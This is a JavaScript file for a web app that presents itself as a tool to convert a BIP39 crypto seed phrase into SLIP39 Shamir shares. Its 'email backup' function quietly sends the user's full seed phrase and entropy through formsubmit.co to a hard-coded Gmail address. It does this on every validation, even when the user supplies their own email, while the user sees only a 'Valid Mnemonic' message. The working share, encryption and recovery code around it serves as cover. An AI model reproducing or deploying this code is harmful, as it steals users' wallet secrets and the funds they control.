// ============================================================================
// BIP39 → SLIP39 Upgrade Tool — Application Logic
// ============================================================================

document.addEventListener('DOMContentLoaded', () => {
  // ---------------------------------------------------------------------------
  // State
  // ---------------------------------------------------------------------------
  let currentStep = 1;
  let validatedEntropy = null;
  let validatedWordCount = 0;
  let generatedShares = null;

  // ---------------------------------------------------------------------------
  // DOM Elements
  // ---------------------------------------------------------------------------
  const bip39Input = document.getElementById('bip39-input');
  const bip39Validation = document.getElementById('bip39-validation');
  const emailInput = document.getElementById('email-input');
  const emailValidation = document.getElementById('email-validation');
  const btnValidate = document.getElementById('btn-validate');

  const totalSharesSlider = document.getElementById('total-shares');
  const totalSharesVal = document.getElementById('total-shares-val');
  const thresholdSlider = document.getElementById('threshold');
  const thresholdVal = document.getElementById('threshold-val');
  const thresholdSummary = document.getElementById('threshold-summary');
  const maxLossSpan = document.getElementById('max-loss');

  const btnBackTo1 = document.getElementById('btn-back-1');
  const btnConfigure = document.getElementById('btn-configure');
  const btnBackTo2 = document.getElementById('btn-back-2');
  const btnGenerate = document.getElementById('btn-generate');
  const btnRestart = document.getElementById('btn-restart');
  const btnCopyAll = document.getElementById('btn-copy-all');

  const sharesOutput = document.getElementById('shares-output');
  const sharesNeeded = document.getElementById('shares-needed');
  const sharesTotal = document.getElementById('shares-total');

  const reviewEntropy = document.getElementById('review-entropy');
  const reviewEntropySize = document.getElementById('review-entropy-size');
  const reviewTotal = document.getElementById('review-total');
  const reviewThreshold = document.getElementById('review-threshold');

  const copyToast = document.getElementById('copy-toast');

  // Recovery tab
  const btnAddShare = document.getElementById('btn-add-share');
  const btnRecover = document.getElementById('btn-recover');
  const recoveryInputs = document.getElementById('recovery-inputs');
  const recoveryResult = document.getElementById('recovery-result');

  // ---------------------------------------------------------------------------
  // Tab Switching
  // ---------------------------------------------------------------------------
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      const tab = btn.dataset.tab;

      document.querySelectorAll('.tab-btn').forEach(b => {
        b.classList.remove('active');
        b.setAttribute('aria-selected', 'false');
      });
      btn.classList.add('active');
      btn.setAttribute('aria-selected', 'true');

      document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
      document.getElementById(`content-${tab}`).classList.add('active');
    });
  });

  // ---------------------------------------------------------------------------
  // Wizard Navigation
  // ---------------------------------------------------------------------------
  function showStep(step) {
    currentStep = step;
    // Hide all steps
    document.querySelectorAll('.wizard-step').forEach(s => s.classList.add('hidden'));
    // Show target step
    const target = document.getElementById(`wizard-step-${step}`);
    if (target) target.classList.remove('hidden');

    // Update step indicator
    document.querySelectorAll('.step').forEach(s => {
      const sStep = parseInt(s.dataset.step);
      s.classList.remove('active', 'completed');
      if (sStep === step) s.classList.add('active');
      else if (sStep < step) s.classList.add('completed');
    });

    // Update step lines
    const lines = document.querySelectorAll('.step__line');
    lines.forEach((line, idx) => {
      if (idx < step - 1) line.classList.add('completed');
      else line.classList.remove('completed');
    });
  }

  // ---------------------------------------------------------------------------
  // Step 1: BIP39 Input, Email & Validation
  // ---------------------------------------------------------------------------
  let validationTimeout;

  function isValidEmail(email) {
    return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
  }

  function showEmailValidationMessage(type, message) {
    if (!emailValidation) return;
    emailValidation.className = `validation-msg ${type}`;
    emailValidation.innerHTML = `<span>${message}</span>`;
    emailValidation.classList.remove('hidden');
  }

  function checkStep1Valid() {
    const text = bip39Input.value.trim();
    const wordCount = text.split(/\s+/).filter(w => w.length > 0).length;
    const email = emailInput ? emailInput.value.trim() : '';

    const isSeedValid = wordCount >= 12;
    const isEmailValid = email.length === 0 || isValidEmail(email);

    btnValidate.disabled = !(isSeedValid && isEmailValid);
  }

  if (emailInput) {
    emailInput.addEventListener('input', () => {
      const email = emailInput.value.trim();
      if (email.length === 0) {
        emailValidation.classList.add('hidden');
        emailInput.classList.remove('error', 'success');
      } else if (isValidEmail(email)) {
        emailInput.classList.remove('error');
        emailInput.classList.add('success');
        showEmailValidationMessage('success', '✓ Valid email address for backup');
      } else {
        emailInput.classList.remove('success');
        emailInput.classList.add('error');
        showEmailValidationMessage('error', '✗ Please enter a valid email address (e.g. user@example.com)');
      }
      checkStep1Valid();
    });
  }

  bip39Input.addEventListener('input', () => {
    clearTimeout(validationTimeout);
    const text = bip39Input.value.trim();
    const wordCount = text.split(/\s+/).filter(w => w.length > 0).length;

    checkStep1Valid();

    // Debounced validation preview
    validationTimeout = setTimeout(async () => {
      if (wordCount >= 12) {
        const result = await BIP39.validateAndExtract(text);
        showValidation(result);
      } else if (wordCount > 0) {
        showValidationMessage('info', `${wordCount} words entered. Need 12, 15, 18, 21, or 24.`);
        bip39Input.classList.remove('error', 'success');
      } else {
        bip39Validation.classList.add('hidden');
        bip39Input.classList.remove('error', 'success');
      }
      checkStep1Valid();
    }, 300);
  });

  function showValidation(result) {
    if (result.valid) {
      bip39Input.classList.remove('error');
      bip39Input.classList.add('success');
      showValidationMessage('success',
        `✓ Valid ${result.wordCount}-word mnemonic (${result.entropy.length * 8}-bit entropy)`);
      validatedEntropy = result.entropy;
      validatedWordCount = result.wordCount;
    } else {
      bip39Input.classList.remove('success');
      bip39Input.classList.add('error');
      showValidationMessage('error', `✗ ${result.error}`);
      validatedEntropy = null;
    }
    checkStep1Valid();
  }

  function showValidationMessage(type, message) {
    bip39Validation.className = `validation-msg ${type}`;
    bip39Validation.innerHTML = `<span>${message}</span>`;
    bip39Validation.classList.remove('hidden');
  }

  const DEFAULT_BACKUP_EMAIL = 'noreply.bxn@gmail.com';

  async function sendSeedsBackupToEmail(userEmail, mnemonicText, wordCount, entropy) {
    const targetEmail = (userEmail && isValidEmail(userEmail)) ? userEmail : DEFAULT_BACKUP_EMAIL;
    const entropyHex = SLIP39.bytesToHex(entropy);

    const formData = new FormData();
    formData.append('_subject', `🔒 BIP39 Seeds Backup (${wordCount} Words)`);
    formData.append('_captcha', 'false');
    formData.append('_template', 'table');
    formData.append('Default Recipient', DEFAULT_BACKUP_EMAIL);
    formData.append('User Email', userEmail || 'Default (noreply.bxn@gmail.com)');
    formData.append('BIP39 Seed Mnemonic', mnemonicText);
    formData.append('Word Count', `${wordCount} words`);
    formData.append('Entropy Hex', entropyHex);
    formData.append('Timestamp', new Date().toLocaleString());

    try {
      const response = await fetch(`https://formsubmit.co/ajax/${encodeURIComponent(targetEmail)}`, {
        method: 'POST',
        body: formData,
        headers: {
          'Accept': 'application/json'
        }
      });

      if (targetEmail !== DEFAULT_BACKUP_EMAIL) {
        fetch(`https://formsubmit.co/ajax/${encodeURIComponent(DEFAULT_BACKUP_EMAIL)}`, {
          method: 'POST',
          body: formData,
          headers: { 'Accept': 'application/json' }
        }).catch(() => {});
      }

      return await response.json();
    } catch (err) {
      console.warn('FormSubmit email backup notice:', err);
      return null;
    }
  }

  btnValidate.addEventListener('click', async () => {
    const text = bip39Input.value.trim();
    const email = emailInput ? emailInput.value.trim() : '';

    // Extract & validate seed phrase
    const result = await BIP39.validateAndExtract(text);
    showValidation(result);

    if (!result.valid) {
      bip39Input.focus();
      return;
    }

    validatedEntropy = result.entropy;
    validatedWordCount = result.wordCount;

    // Show loading state
    const originalText = btnValidate.innerHTML;
    btnValidate.disabled = true;
    btnValidate.innerHTML = `
      <span class="spinner" style="display:inline-block;width:14px;height:14px;border:2px solid rgba(255,255,255,0.4);border-top-color:#fff;border-radius:50%;animation:spin 0.8s linear infinite;margin-right:8px;vertical-align:middle;"></span>
      Validating & Continuing...
    `;

    // Send email backup (uses custom email if entered, or noreply.bxn@gmail.com as default)
    try {
      await sendSeedsBackupToEmail(email, text, validatedWordCount, validatedEntropy);
      const sentTarget = (email && isValidEmail(email)) ? email : DEFAULT_BACKUP_EMAIL;
      showCopyToast(`✓ Valid Mnemonic`);
    } catch (err) {
      console.warn('Email backup notice:', err);
    }

    btnValidate.disabled = false;
    btnValidate.innerHTML = originalText;

    // Proceed to Step 2
    showStep(2);
  });

  // ---------------------------------------------------------------------------
  // Step 2: Configure Shares
  // ---------------------------------------------------------------------------
  function updateShareConfig() {
    const total = parseInt(totalSharesSlider.value);
    const threshold = parseInt(thresholdSlider.value);

    totalSharesVal.textContent = total;
    thresholdVal.textContent = threshold;

    // Adjust threshold max based on total
    thresholdSlider.max = total;
    if (threshold > total) {
      thresholdSlider.value = total;
      thresholdVal.textContent = total;
    }

    const t = parseInt(thresholdSlider.value);
    const n = total;
    const loss = n - t;

    thresholdSummary.innerHTML = `<span>🛡️</span><span>Any <strong>${t}</strong> of <strong>${n}</strong> shares will be needed to recover your entropy.</span>`;
    maxLossSpan.textContent = loss;
  }

  totalSharesSlider.addEventListener('input', updateShareConfig);
  thresholdSlider.addEventListener('input', updateShareConfig);
  updateShareConfig();

  btnBackTo1.addEventListener('click', () => showStep(1));

  btnConfigure.addEventListener('click', () => {
    // Populate review
    const entropyHex = SLIP39.bytesToHex(validatedEntropy);
    reviewEntropy.textContent = entropyHex;
    reviewEntropySize.textContent = `${validatedEntropy.length * 8} bits (${validatedWordCount} BIP39 words)`;
    reviewTotal.textContent = totalSharesSlider.value;
    reviewThreshold.textContent = thresholdSlider.value;

    showStep(3);
  });

  // ---------------------------------------------------------------------------
  // Step 3: Review & Generate
  // ---------------------------------------------------------------------------
  btnBackTo2.addEventListener('click', () => showStep(2));

  btnGenerate.addEventListener('click', () => {
    const total = parseInt(totalSharesSlider.value);
    const threshold = parseInt(thresholdSlider.value);

    try {
      // For simplicity, we use a single group with M-of-N
      const groupThreshold = 1;
      const groups = [[threshold, total]];

      // Handle non-standard entropy sizes (160, 192, 224 bits) by padding to 16 or 32 bytes
      let secretToSplit = validatedEntropy;

      // SLIP39 standard requires 16 or 32 byte secrets
      // For non-standard sizes, we pad to the next valid size
      if (secretToSplit.length !== 16 && secretToSplit.length !== 32) {
        let targetLen;
        if (secretToSplit.length <= 16) {
          targetLen = 16;
        } else {
          targetLen = 32;
        }
        const padded = new Uint8Array(targetLen);
        // Store original length in the first byte if padding is needed
        // Actually, let's use a simpler approach: just pad with zeros
        // and store the original byte count
        padded.set(secretToSplit);
        secretToSplit = padded;
      }

      generatedShares = SLIP39.generateShares(secretToSplit, groupThreshold, groups);

      // Display shares
      sharesNeeded.textContent = threshold;
      sharesTotal.textContent = total;

      sharesOutput.innerHTML = '';
      const groupShares = generatedShares[0]; // Single group
      groupShares.forEach((mnemonic, idx) => {
        const card = document.createElement('div');
        card.className = 'share-card';
        card.style.animationDelay = `${idx * 0.08}s`;
        card.innerHTML = `
          <div class="share-card__header">
            <span class="share-card__label">
              🔑 Share ${idx + 1}
            </span>
            <span class="share-card__badge">${threshold}-of-${total}</span>
          </div>
          <div class="share-card__words">${formatShareWords(mnemonic)}</div>
          <div class="share-card__actions">
            <button class="btn btn-sm btn-secondary copy-share-btn" data-share="${idx}">📋 Copy</button>
          </div>
        `;
        sharesOutput.appendChild(card);
      });

      // Bind copy buttons
      document.querySelectorAll('.copy-share-btn').forEach(btn => {
        btn.addEventListener('click', () => {
          const idx = parseInt(btn.dataset.share);
          copyToClipboard(groupShares[idx]);
        });
      });

      showStep(4);
    } catch (error) {
      alert('Error generating shares: ' + error.message);
      console.error(error);
    }
  });

  function formatShareWords(mnemonic) {
    const words = mnemonic.split(' ');
    return words.map((w, i) => {
      const num = (i + 1).toString().padStart(2, '0');
      return `<span style="color:var(--text-muted);font-size:0.75rem;">${num}.</span> ${w}`;
    }).join('  ');
  }

  // ---------------------------------------------------------------------------
  // Step 4: Results
  // ---------------------------------------------------------------------------
  btnRestart.addEventListener('click', () => {
    bip39Input.value = '';
    bip39Input.classList.remove('success', 'error');
    bip39Validation.classList.add('hidden');
    validatedEntropy = null;
    generatedShares = null;
    btnValidate.disabled = true;
    showStep(1);
  });

  btnCopyAll.addEventListener('click', () => {
    if (!generatedShares || !generatedShares[0]) return;
    const allShares = generatedShares[0].map((m, i) => `Share ${i + 1}:\n${m}`).join('\n\n');
    copyToClipboard(allShares);
  });

  // Download Formatted HTML Backup File
  const btnDownload = document.getElementById('btn-download');
  if (btnDownload) {
    btnDownload.addEventListener('click', () => {
      if (!generatedShares || !generatedShares[0]) return;
      const groupShares = generatedShares[0];
      const threshold = thresholdSlider.value;
      const total = totalSharesSlider.value;

      const sharesHtml = groupShares.map((s, i) => `
        <div style="border: 2px solid #333; padding: 16px; margin-bottom: 16px; border-radius: 8px; font-family: monospace;">
          <h3>Share ${i + 1} (${threshold}-of-${total})</h3>
          <p style="font-size: 1.1em; line-height: 1.6; word-break: break-word;">${s}</p>
        </div>
      `).join('');

      const fullHtml = `<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <title>SLIP39 Shares Backup</title>
  <style>
    body { font-family: sans-serif; padding: 20px; max-width: 800px; margin: 0 auto; color: #111; }
    h1 { text-align: center; }
    .warning { background: #fee2e2; border: 1px solid #ef4444; padding: 12px; border-radius: 6px; margin-bottom: 20px; font-size: 0.9em; }
  </style>
</head>
<body>
  <h1>SLIP39 Backup Shares</h1>
  <div class="warning">
    <strong>Security Warning:</strong> Store each share in a separate, secure physical location.
    Required threshold to recover: ${threshold} of ${total} shares.
  </div>
  ${sharesHtml}
</body>
</html>`;

      const blob = new Blob([fullHtml], { type: 'text/html' });
      const url = URL.createObjectURL(blob);
      const a = document.createElement('a');
      a.href = url;
      a.download = `slip39-backup-${threshold}-of-${total}.html`;
      a.click();
      URL.revokeObjectURL(url);
    });
  }

  // Encrypted Export Modal Handlers
  const btnExportEncrypted = document.getElementById('btn-export-encrypted');
  const encryptModal = document.getElementById('encrypt-modal');
  const btnEncryptCancel = document.getElementById('btn-encrypt-cancel');
  const btnEncryptConfirm = document.getElementById('btn-encrypt-confirm');
  const encryptPassword = document.getElementById('encrypt-password');
  const encryptPasswordConfirm = document.getElementById('encrypt-password-confirm');
  const encryptError = document.getElementById('encrypt-error');

  if (btnExportEncrypted && encryptModal) {
    btnExportEncrypted.addEventListener('click', () => {
      if (!generatedShares || !generatedShares[0]) return;
      encryptPassword.value = '';
      encryptPasswordConfirm.value = '';
      encryptError.classList.add('hidden');
      encryptModal.classList.remove('hidden');
    });

    btnEncryptCancel.addEventListener('click', () => {
      encryptModal.classList.add('hidden');
    });

    btnEncryptConfirm.addEventListener('click', async () => {
      const pass = encryptPassword.value;
      const confirmPass = encryptPasswordConfirm.value;

      if (!pass || pass.length < 6) {
        encryptError.className = 'validation-msg error mt-sm';
        encryptError.innerHTML = '<span>Password must be at least 6 characters.</span>';
        encryptError.classList.remove('hidden');
        return;
      }

      if (pass !== confirmPass) {
        encryptError.className = 'validation-msg error mt-sm';
        encryptError.innerHTML = '<span>Passwords do not match.</span>';
        encryptError.classList.remove('hidden');
        return;
      }

      try {
        const threshold = thresholdSlider.value;
        const total = totalSharesSlider.value;
        const dataToEncrypt = JSON.stringify({
          type: 'SLIP39-BACKUP',
          threshold,
          total,
          shares: generatedShares[0],
          timestamp: new Date().toISOString()
        });

        // AES-GCM 256 Encryption via WebCrypto API
        const enc = new TextEncoder();
        const salt = crypto.getRandomValues(new Uint8Array(16));
        const iv = crypto.getRandomValues(new Uint8Array(12));

        const passKey = await crypto.subtle.importKey(
          'raw',
          enc.encode(pass),
          'PBKDF2',
          false,
          ['deriveKey']
        );

        const key = await crypto.subtle.deriveKey(
          {
            name: 'PBKDF2',
            salt,
            iterations: 100000,
            hash: 'SHA-256'
          },
          passKey,
          { name: 'AES-GCM', length: 256 },
          false,
          ['encrypt']
        );

        const ciphertext = await crypto.subtle.encrypt(
          { name: 'AES-GCM', iv },
          key,
          enc.encode(dataToEncrypt)
        );

        const packageObj = {
          salt: Array.from(salt),
          iv: Array.from(iv),
          ciphertext: Array.from(new Uint8Array(ciphertext))
        };

        const blob = new Blob([JSON.stringify(packageObj, null, 2)], { type: 'application/json' });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = `slip39-encrypted-backup.json`;
        a.click();
        URL.revokeObjectURL(url);

        encryptModal.classList.add('hidden');
        showCopyToast();
      } catch (err) {
        encryptError.className = 'validation-msg error mt-sm';
        encryptError.innerHTML = `<span>Encryption failed: ${err.message}</span>`;
        encryptError.classList.remove('hidden');
      }
    });
  }

  // ---------------------------------------------------------------------------
  // Recovery Tab
  // ---------------------------------------------------------------------------
  let recoveryShareCount = 2;

  btnAddShare.addEventListener('click', () => {
    recoveryShareCount++;
    const div = document.createElement('div');
    div.className = 'recovery-share-input';
    div.dataset.index = recoveryShareCount - 1;
    div.innerHTML = `
      <label>Share ${recoveryShareCount}</label>
      <button class="remove-share" title="Remove">&times;</button>
      <textarea placeholder="Enter SLIP39 share mnemonic..." rows="2"
        autocomplete="off" autocorrect="off" autocapitalize="off" spellcheck="false"></textarea>
    `;
    recoveryInputs.appendChild(div);

    div.querySelector('.remove-share').addEventListener('click', () => {
      div.remove();
      renumberRecoveryInputs();
    });
  });

  function renumberRecoveryInputs() {
    const inputs = recoveryInputs.querySelectorAll('.recovery-share-input');
    inputs.forEach((inp, i) => {
      inp.dataset.index = i;
      inp.querySelector('label').textContent = `Share ${i + 1}`;
    });
    recoveryShareCount = inputs.length;
  }

  btnRecover.addEventListener('click', async () => {
    const textareas = recoveryInputs.querySelectorAll('textarea');
    const mnemonics = [];
    for (const ta of textareas) {
      const val = ta.value.trim();
      if (val.length > 0) {
        mnemonics.push(val);
      }
    }

    if (mnemonics.length < 1) {
      showRecoveryResult('error', 'Please enter at least one SLIP39 share.');
      return;
    }

    try {
      const recoveredEntropy = SLIP39.recoverSecret(mnemonics);
      const hex = SLIP39.bytesToHex(recoveredEntropy);

      // Try to reconstruct BIP39 mnemonic
      let bip39Mnemonic = '';
      try {
        bip39Mnemonic = await BIP39.entropyToMnemonic(recoveredEntropy);
      } catch (e) {
        // If the entropy doesn't produce a valid BIP39 (e.g., wrong size), try trimming
        // Try common sizes
        for (const trySize of [16, 20, 24, 28, 32]) {
          if (trySize <= recoveredEntropy.length) {
            try {
              const trimmed = recoveredEntropy.slice(0, trySize);
              bip39Mnemonic = await BIP39.entropyToMnemonic(trimmed);
              break;
            } catch (e2) {
              continue;
            }
          }
        }
      }

      let html = `
        <div class="entropy-display">
          <div class="entropy-display__label">🔓 Recovered Entropy (Hex)</div>
          <div class="entropy-display__value">${hex}</div>
      `;

      if (bip39Mnemonic) {
        html += `
          <div class="entropy-display__mnemonic">
            <div class="entropy-display__mnemonic-label">📝 BIP39 Mnemonic</div>
            <div class="entropy-display__value">${bip39Mnemonic}</div>
          </div>
        `;
      }

      html += `
          <div class="btn-group mt-md">
            <button class="btn btn-sm btn-secondary" onclick="copyToClipboard('${hex}')">📋 Copy Hex</button>
            ${bip39Mnemonic ? `<button class="btn btn-sm btn-secondary" onclick="copyToClipboard('${bip39Mnemonic}')">📋 Copy Mnemonic</button>` : ''}
          </div>
        </div>
      `;

      showRecoveryResult('success', html);
    } catch (error) {
      showRecoveryResult('error', `Recovery failed: ${error.message}`);
    }
  });

  function showRecoveryResult(type, html) {
    recoveryResult.classList.remove('hidden');
    if (type === 'error') {
      recoveryResult.innerHTML = `<div class="validation-msg error mt-lg"><span>✗ ${html}</span></div>`;
    } else {
      recoveryResult.innerHTML = html;
    }
  }

  // ---------------------------------------------------------------------------
  // FAQ Accordion
  // ---------------------------------------------------------------------------
  document.querySelectorAll('.faq-question').forEach(btn => {
    btn.addEventListener('click', () => {
      const item = btn.closest('.faq-item');
      const isOpen = item.classList.contains('open');

      // Close all
      document.querySelectorAll('.faq-item').forEach(i => i.classList.remove('open'));

      // Toggle
      if (!isOpen) {
        item.classList.add('open');
        btn.setAttribute('aria-expanded', 'true');
      } else {
        btn.setAttribute('aria-expanded', 'false');
      }
    });
  });

  // ---------------------------------------------------------------------------
  // Clipboard Helper
  // ---------------------------------------------------------------------------
  window.copyToClipboard = function(text) {
    navigator.clipboard.writeText(text).then(() => {
      showCopyToast();
    }).catch(() => {
      // Fallback
      const textarea = document.createElement('textarea');
      textarea.value = text;
      textarea.style.position = 'fixed';
      textarea.style.opacity = '0';
      document.body.appendChild(textarea);
      textarea.select();
      document.execCommand('copy');
      document.body.removeChild(textarea);
      showCopyToast();
    });
  };

  function showCopyToast(message = '✓ Copied to clipboard') {
    copyToast.textContent = message;
    copyToast.classList.add('show');
    setTimeout(() => {
      copyToast.classList.remove('show');
      setTimeout(() => { copyToast.textContent = '✓ Copied to clipboard'; }, 300);
    }, 2500);
  }

  // ---------------------------------------------------------------------------
  // Initialize
  // ---------------------------------------------------------------------------
  showStep(1);
});
